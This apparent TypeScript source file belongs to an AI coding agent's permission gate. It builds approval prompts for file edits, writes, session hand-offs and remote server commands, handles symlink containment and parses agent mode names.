function buildEditRequest(tool: ToolRequest, cwd: string): PermissionRequest {
  const filePath = String(tool.input.path ?? "");
  const original = readFileSafe(path.resolve(cwd, filePath));
  // `edit` carries one change as plain arguments; `batch_edit` carries many in
  // `edits`. The preview has to understand both.
  const edits = Array.isArray(tool.input.edits)
    ? (tool.input.edits as Array<{
        oldText?: string;
        newText?: string;
        replaceAll?: boolean;
      }>)
    : typeof tool.input.oldText === "string"
      ? [
          {
            oldText: tool.input.oldText,
            newText:
              typeof tool.input.newText === "string" ? tool.input.newText : "",
            replaceAll: tool.input.replaceAll === true,
          },
        ]
      : [];

  return {
    type: "edit_file",
    tool,
    displayName: "Edit file",
    filePath,
    originalContent: original,
    newContent: applyEdits(original, edits),
  };
}

function buildWriteRequest(tool: ToolRequest, cwd: string): PermissionRequest {
  const filePath = String(tool.input.path ?? "");
  const absolute = path.resolve(cwd, filePath);
  const exists = fs.existsSync(absolute);

  return {
    type: "write_file",
    tool,
    displayName: exists ? "Overwrite file" : "Create file",
    filePath,
    originalContent: exists ? readFileSafe(absolute) : "",
    content: String(tool.input.content ?? ""),
    isNewFile: !exists,
  };
}

/**
 * Whether a hand-off from `dir` gets a checkout of its own: the host makes
 * one when git there has a last commit to make it from (headCommit), so the
 * card asks git the same question. Asked before the gate runs (the tool_call
 * handler awaits it), so the permission check itself never waits on git.
 */
export async function hasLastCommit(dir: string): Promise<boolean> {
  return execFileAsync(
    "git",
    ["-C", dir, "rev-parse", "--verify", "--quiet", "HEAD"],
    { timeout: 5_000 }
  ).then(
    () => true,
    () => false
  );
}

/** `hand_off_session`'s card: the new chat's title, its whole brief, and where it will work. */
function buildHandOffRequest(
  tool: ToolRequest,
  ownCheckout: boolean
): PermissionRequest {
  return {
    type: "hand_off",
    tool,
    displayName: "Start a new chat",
    title: String(tool.input.title ?? "").trim(),
    brief: String(tool.input.prompt ?? "").trim(),
    ownCheckout,
  };
}

/**
 * A command or a write on one of the user's servers. Accept-edits waves it
 * through: the desktop's once-per-server card in the chat still asks first
 * (as in Auto). Supervised asks every time, on a card with the exact command
 * or file, and never with a tool-wide "always", which would approve every
 * command on every server.
 */
/** A whole new text for a file, as the card shows it: its start and its end. */
const wholeFile = (content: string) =>
  content.length <= 1600
    ? `${content.length} characters:\n${content}`
    : `${content.length} characters, start and end:\n${content.slice(0, 1000)}\n[…]\n${content.slice(-500)}`;

function gateServerTool(tool: ToolRequest, options: GateOptions): Gate {
  if (options.mode === AgentMode.AcceptEdits) return { kind: "allow" };
  const server = String(tool.input.server ?? "");
  const write = tool.name === "server_write_file";
  const detail = !write
    ? `${tool.input.sudo === true ? "sudo " : ""}${String(tool.input.command ?? "")}`
    : typeof tool.input.old_text === "string"
      ? `${String(tool.input.path ?? "")}: ${JSON.stringify(tool.input.old_text)} → ${JSON.stringify(String(tool.input.new_text ?? ""))}`
      : `${String(tool.input.path ?? "")} (${wholeFile(String(tool.input.content ?? ""))})`;
  return {
    kind: "ask",
    request: {
      type: "generic",
      tool,
      displayName: tool.name,
      toolName: tool.name,
      inputSummary: `[${server}] ${write ? (tool.input.sudo === true ? "sudo write " : "write ") : "$ "}${detail}`,
    },
  };
}

function buildGenericRequest(tool: ToolRequest): PermissionRequest {
  return {
    type: "generic",
    tool,
    // A sub-agent acts many times off one approval, so the card says so.
    displayName: SUBAGENT_TOOLS.has(tool.name)
      ? `${tool.name} (runs unsupervised)`
      : tool.name,
    toolName: tool.name,
    inputSummary: summarize(tool.input),
  };
}

/**
 * Preview an edit so the approval prompt can show a real diff. Each edit is
 * resolved through the same cascade the edit tool uses, or the diff approved is
 * not the diff written. Every `oldText` matches the ORIGINAL file, not the
 * previous edit's result. An edit that cannot be resolved is left alone: the
 * tool raises the real error, and a half-applied preview is worse than none.
 */
function applyEdits(
  original: string,
  edits: ReadonlyArray<{
    oldText?: string;
    newText?: string;
    replaceAll?: boolean;
  }>
): string {
  const source = prepareEditContent(original);
  const patches: Array<{ start: number; end: number; text: string }> = [];

  for (const edit of edits) {
    const oldText = source.normalize(edit.oldText ?? "");
    const newText = source.normalize(edit.newText ?? "");

    if (!oldText) {
      continue;
    }

    const resolved = resolveEdit(
      source.content,
      oldText,
      newText,
      edit.replaceAll === true
    );

    if (!resolved.ok) {
      continue;
    }

    for (const range of resolved.ranges) {
      patches.push({ ...range, text: newText });
    }
  }

  // Index splicing, never String.replace: `$&` and friends in a replacement
  // string are pattern syntax to replace() and would corrupt the preview.
  if (patches.length === 0) return original;
  return source.restore(spliceRanges(source.content, patches));
}

function readFileSafe(absolutePath: string): string {
  try {
    return fs.readFileSync(absolutePath, "utf8");
  } catch {
    return "";
  }
}

/**
 * The path to show in an out-of-workspace prompt. Usually the plain resolved
 * path (`/etc/hosts`, not macOS's `/private/etc/hosts`). The exception is a
 * path that LOOKS inside the workspace but leaves it through a link: there
 * `link.ts` says nothing about `/etc/hosts`, so the real target is shown.
 */
function pathToShow(lexical: string, cwd: string): string {
  const relative = path.relative(path.resolve(cwd), lexical);
  const looksInside =
    relative === "" ||
    (!relative.startsWith("..") && !path.isAbsolute(relative));

  // Only the label; when the path will not resolve there is nothing better to
  // show than what the model asked for. The gate itself refuses separately.
  return looksInside ? (realPathOf(lexical) ?? lexical) : lexical;
}

/**
 * Containment with symlinks followed: a link inside the workspace that points
 * outside it is outside it.
 */
function isInside(candidate: string, directory: string): boolean {
  return isInsideDirectory(candidate, directory);
}

function summarize(input: Record<string, unknown>): string {
  const summary = JSON.stringify(input);

  return summary.length > 400 ? `${summary.slice(0, 400)}…` : summary;
}

/** The modes a user can name, for help text and error messages. */
export const MODE_NAMES = [
  "default",
  "acceptedits",
  "plan",
  "auto",
  "yolo",
] as const;

/**
 * A mode name, or null when it is not one. `parseMode` falls back to Normal
 * because on the wire an unknown mode is version skew; from a person it is a
 * typo, and a silent fallback gives `--mode planing` a writable session that
 * the header line calls read-only.
 */
export function parseModeStrict(raw: string | undefined): AgentMode | null {
  switch ((raw ?? "").trim().toUpperCase()) {
    case "DEFAULT":
    case "NORMAL":
      return AgentMode.Normal;
    case "ACCEPTEDITS":
      return AgentMode.AcceptEdits;
    case "PLAN":
      return AgentMode.PlanMode;
    case "AUTO":
      return AgentMode.Auto;
    case "YOLO":
      return AgentMode.Yolo;
    // Spawn-only: the session refuses a switch into it (or out of it).
    case "UNATTENDED":
      return AgentMode.Unattended;
    default:
      return null;
  }
}

export function parseMode(raw: string | undefined): AgentMode {
  return parseModeStrict(raw) ?? AgentMode.Normal;
}
